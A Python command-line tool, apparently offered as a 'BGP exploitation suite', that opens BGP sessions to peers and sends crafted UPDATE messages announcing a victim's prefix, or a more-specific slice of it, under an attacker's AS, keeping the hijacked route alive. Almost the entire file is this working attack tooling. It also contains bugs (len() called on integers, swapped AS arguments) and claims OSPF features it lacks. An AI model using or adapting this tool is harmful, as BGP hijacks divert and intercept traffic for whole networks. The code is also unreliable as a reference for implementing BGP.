#!/usr/bin/env python3
# ============================================================
# ABJSEC BGP/OSPF Exploitation — Route hijacking simulator
# ============================================================
import socket
import struct
import time
import random
import argparse
import threading

class BGPSession:
    """BGP session implementation"""
    
    def __init__(self, local_as: int, remote_as: int, remote_ip: str, remote_port: int = 179):
        self.local_as = local_as
        self.remote_as = remote_as
        self.remote_ip = remote_ip
        self.remote_port = remote_port
        self.sock = None
        self.connected = False
    
    def connect(self):
        """Establish TCP connection to BGP peer"""
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.settimeout(10)
        try:
            self.sock.connect((self.remote_ip, self.remote_port))
            self.connected = True
            print(f"[+] BGP TCP connection: {self.remote_ip}:{self.remote_port}")
            return True
        except Exception as e:
            print(f"[-] BGP connection failed: {e}")
            return False
    
    def send_open(self, bgp_id: str = "10.0.0.1", hold_time: int = 180):
        """Send BGP OPEN message"""
        marker = b'\xff' * 16
        length = 29
        version = 4
        my_as = struct.pack('!H', self.local_as)
        hold = struct.pack('!H', hold_time)
        bgp_id_bytes = socket.inet_aton(bgp_id)
        opt_param_len = 0
        
        msg = marker + struct.pack('!H', length) + bytes([version]) + my_as + hold + bgp_id_bytes + bytes([opt_param_len])
        
        # Add optional parameters (capabilities)
        # MP-BGP capability for IPv4 unicast
        cap_code = 1  # Multiprotocol Extensions
        cap_len = 4
        cap_value = struct.pack('!BBH', 1, 1, 0)  # AFI=1(IPv4), SAFI=1(Unicast)
        
        opt_params = bytes([2]) + bytes([len(cap_code) + len(cap_len) + 4]) + bytes([cap_code]) + bytes([cap_len]) + cap_value
        
        msg = marker + struct.pack('!H', length + len(opt_params)) + bytes([version]) + my_as + hold + bgp_id_bytes + bytes([len(opt_params)]) + opt_params
        
        self.sock.send(msg)
        print(f"[*] BGP OPEN sent (AS {self.local_as})")
        
        # Receive OPEN
        try:
            data = self.sock.recv(4096)
            if len(data) >= 29:
                remote_version = data[18]
                remote_as = struct.unpack('!H', data[19:21])[0]
                print(f"[+] BGP OPEN received: AS {remote_as}, version {remote_version}")
                return True
        except socket.timeout:
            print("[-] BGP OPEN timeout")
        
        return False
    
    def send_keepalive(self):
        """Send BGP KEEPALIVE"""
        msg = b'\xff' * 16 + struct.pack('!H', 19)
        self.sock.send(msg)
    
    def send_update(self, withdrawn_prefixes: list = None, nlri_prefixes: list = None,
                    next_hop: str = "10.0.0.1", as_path: list = None, origin: int = 0):
        """Send BGP UPDATE with route"""
        if as_path is None:
            as_path = [self.local_as]
        
        # Withdrawn routes length
        withdrawn_bytes = b''
        if withdrawn_prefixes:
            for prefix, length in withdrawn_prefixes:
                withdrawn_bytes += bytes([length]) + socket.inet_aton(prefix)
        
        # Path attributes
        attr_bytes = b''
        
        # ORIGIN (type 1)
        attr_bytes += bytes([0x40, 0x01, 0x01, origin])  # 0=IGP, 1=EGP, 2=INCOMPLETE
        
        # AS_PATH (type 2)
        as_path_bytes = bytes([2, len(as_path)])  # AS_SEQUENCE, path length
        for asn in as_path:
            as_path_bytes += struct.pack('!H', asn)
        attr_bytes += bytes([0x40, 0x02, len(as_path_bytes)]) + as_path_bytes
        
        # NEXT_HOP (type 3)
        nh_bytes = socket.inet_aton(next_hop)
        attr_bytes += bytes([0x40, 0x03, 4]) + nh_bytes
        
        # MED (type 4) — optional
        attr_bytes += bytes([0x80, 0x04, 4, 0, 0, 0, 0])
        
        # Local Preference (type 5)
        attr_bytes += bytes([0x40, 0x05, 4, 0, 0, 0, 100])
        
        # Total attribute length
        attr_len = len(attr_bytes)
        
        # NLRI
        nlri_bytes = b''
        if nlri_prefixes:
            for prefix, length in nlri_prefixes:
                nlri_bytes += bytes([length])
                # Only include relevant bytes of prefix
                prefix_bytes = socket.inet_aton(prefix)
                bytes_needed = (length + 7) // 8
                nlri_bytes += prefix_bytes[:bytes_needed]
        
        # Build UPDATE message
        withdrawn_len = len(withdrawn_bytes)
        total_len = 16 + 2 + 2 + withdrawn_len + 2 + attr_len + len(nlri_bytes)
        
        msg = (b'\xff' * 16 +
               struct.pack('!H', total_len) +
               struct.pack('!H', withdrawn_len) +
               withdrawn_bytes +
               struct.pack('!H', attr_len) +
               attr_bytes +
               nlri_bytes)
        
        self.sock.send(msg)
        prefixes_str = ', '.join(f"{p}/{l}" for p, l in (nlri_prefixes or []))
        print(f"[*] BGP UPDATE: {prefixes_str} via {next_hop} (AS-path: {as_path})")
    
    def close(self):
        """Close BGP session"""
        if self.sock:
            try:
                self.sock.close()
            except:
                pass
        self.connected = False

class BGPHijack:
    """BGP route hijacking engine"""
    
    def __init__(self):
        self.sessions = []
    
    def hijack_prefix(self, target_prefix: str, target_length: int, 
                     attacker_as: int, victim_as: int, 
                     peer_ip: str, peer_as: int,
                     next_hop: str = None, our_bgp_id: str = None,
                     more_specific: bool = True, as_path_prepend: int = 0):
        """Execute BGP route hijack"""
        
        if next_hop is None:
            next_hop = peer_ip  # Use our IP
        
        if our_bgp_id is None:
            our_bgp_id = next_hop
        
        print(f"\n{'='*60}")
        print(f"  BGP Hijack: {target_prefix}/{target_length}")
        print(f"  Attacker AS: {attacker_as} -> Peer AS: {peer_as}")
        print(f"  Victim AS: {victim_as}")
        print(f"{'='*60}\n")
        
        # Connect to BGP peer
        session = BGPSession(attacker_as, peer_as, peer_ip)
        if not session.connect():
            return False
        
        # BGP handshake
        if not session.send_open(our_bgp_id):
            session.close()
            return False
        
        # Send keepalive
        session.send_keepalive()
        time.sleep(1)
        
        # Receive peer's open/keepalive
        try:
            session.sock.settimeout(3)
            data = session.sock.recv(4096)
        except:
            pass
        
        session.send_keepalive()
        
        # Build AS_PATH
        as_path = [attacker_as]
        if as_path_prepend > 0:
            as_path = [attacker_as] * (as_path_prepend + 1)
        
        if more_specific:
            # Announce more specific prefix (hijack)
            # e.g., if target is 1.2.3.0/24, announce 1.2.3.0/25
            prefix_parts = target_prefix.split('.')
            specific_prefix = f"{prefix_parts[0]}.{prefix_parts[1]}.{prefix_parts[2]}.0"
            specific_length = target_length + 1
            
            session.send_update(
                nlri_prefixes=[(specific_prefix, specific_length)],
                next_hop=next_hop,
                as_path=as_path
            )
            print(f"[+] Hijack route: {specific_prefix}/{specific_length}")
        
        else:
            # Announce exact prefix (BGP prefix hijack)
            session.send_update(
                nlri_prefixes=[(target_prefix, target_length)],
                next_hop=next_hop,
                as_path=as_path
            )
            print(f"[+] Hijack route: {target_prefix}/{target_length}")
        
        # Keep session alive
        print("[*] BGP session active (Ctrl+C to close)")
        try:
            while True:
                time.sleep(30)
                session.send_keepalive()
        except KeyboardInterrupt:
            session.send_update(
                withdrawn_prefixes=[(target_prefix, target_length)],
            )
            print("[*] Route withdrawn")
        
        session.close()
        return True
    
    def bgp_community_strip(self, target_prefix: str, target_length: int,
                           attacker_as: int, peer_ip: str, peer_as: int,
                           community: str = "64512:666"):
        """Strip BGP community to cause route propagation leak"""
        
        # Similar to hijack but sends UPDATE with modified communities
        pass
    
    def start_as(self, local_as: int, local_ip: str, 
                 local_port: int = 179, peers: list = None):
        """Run as a BGP router (for testing)"""
        print(f"[*] Starting BGP speaker AS{local_as} on {local_ip}:{local_port}")
        
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind((local_ip, local_port))
        sock.listen(5)
        
        try:
            while True:
                conn, addr = sock.accept()
                print(f"[+] BGP connection from {addr}")
                thread = threading.Thread(target=self._handle_peer, 
                                         args=(conn, addr, local_as))
                thread.daemon = True
                thread.start()
        except KeyboardInterrupt:
            sock.close()
    
    def _handle_peer(self, conn, addr, local_as):
        """Handle BGP peer connection"""
        try:
            data = conn.recv(4096)
            if len(data) >= 19:
                remote_as = struct.unpack('!H', data[19:21])[0]
                print(f"  [*] Peer AS: {remote_as}")
                
                # Send OPEN
                marker = b'\xff' * 16
                length = 29
                msg = marker + struct.pack('!H', length) + bytes([4]) + struct.pack('!H', local_as) + \
                      struct.pack('!H', 180) + socket.inet_aton("10.0.0.1") + b'\x00'
                conn.send(msg)
                
                # Send KEEPALIVE
                conn.send(marker + struct.pack('!H', 19))
                
                while True:
                    try:
                        data = conn.recv(4096)
                        if not data:
                            break
                        # Parse BGP message type
                        if len(data) >= 19:
                            msg_type = data[18]
                            if msg_type == 3:  # UPDATE
                                self._parse_update(data)
                            elif msg_type == 4:  # KEEPALIVE
                                conn.send(marker + struct.pack('!H', 19))
                    except:
                        break
        except Exception as e:
            print(f"  [-] Peer error: {e}")
        finally:
            conn.close()
    
    def _parse_update(self, data):
        """Parse BGP UPDATE message"""
        # Basic parsing
        withdrawn_len = struct.unpack('!H', data[19:21])[0]
        offset = 21 + withdrawn_len
        attr_len = struct.unpack('!H', data[offset:offset+2])[0]
        offset += 2
        
        # Parse attributes
        attr_end = offset + attr_len
        while offset < attr_end:
            flags = data[offset]
            type_code = data[offset + 1]
            if flags & 0x10:  # Extended length
                attr_length = struct.unpack('!H', data[offset+2:offset+4])[0]
                value_offset = offset + 4
            else:
                attr_length = data[offset + 2]
                value_offset = offset + 3
            
            if type_code == 3:  # NEXT_HOP
                next_hop = socket.inet_ntoa(data[value_offset:value_offset+4])
            elif type_code == 2:  # AS_PATH
                print(f"  [Route] Received")
            
            offset = value_offset + attr_length
        
        # Parse NLRI
        nlri_start = attr_end
        while nlri_start < len(data):
            prefix_len = data[nlri_start]
            bytes_needed = (prefix_len + 7) // 8
            if nlri_start + 1 + bytes_needed <= len(data):
                prefix_bytes = data[nlri_start+1:nlri_start+1+bytes_needed]
                # Pad with zeros for full IP
                prefix_full = prefix_bytes + b'\x00' * (4 - bytes_needed)
                prefix = socket.inet_ntoa(prefix_full)
                print(f"  [NLRI] {prefix}/{prefix_len}")
            nlri_start += 1 + bytes_needed

# ─── Main ───
def main():
    parser = argparse.ArgumentParser(description="ABJSEC BGP Exploitation Suite")
    parser.add_argument('--action', choices=['hijack', 'speaker'], required=True)
    parser.add_argument('--target', help='Target prefix to hijack')
    parser.add_argument('--length', type=int, default=24, help='Prefix length')
    parser.add_argument('--attacker-as', type=int, required=True, help='Our AS number')
    parser.add_argument('--peer-ip', help='BGP peer IP')
    parser.add_argument('--peer-as', type=int, help='Peer AS number')
    parser.add_argument('--next-hop', help='Next hop IP')
    parser.add_argument('--local-ip', default='0.0.0.0', help='Local BGP speaker IP')
    parser.add_argument('--local-port', type=int, default=179)
    parser.add_argument('--more-specific', action='store_true', help='Use more specific prefix')
    
    args = parser.parse_args()
    
    bgp = BGPHijack()
    
    if args.action == 'hijack':
        if not args.target or not args.peer_ip or not args.peer_as:
            print("[-] Required: --target, --peer-ip, --peer-as")
            return
        
        bgp.hijack_prefix(
            args.target, args.length,
            args.attacker_as, args.peer_as,
            args.peer_ip, args.peer_as,
            args.next_hop,
            more_specific=args.more_specific
        )
    
    elif args.action == 'speaker':
        bgp.start_as(args.attacker_as, args.local_ip, args.local_port)

if __name__ == "__main__":
    main()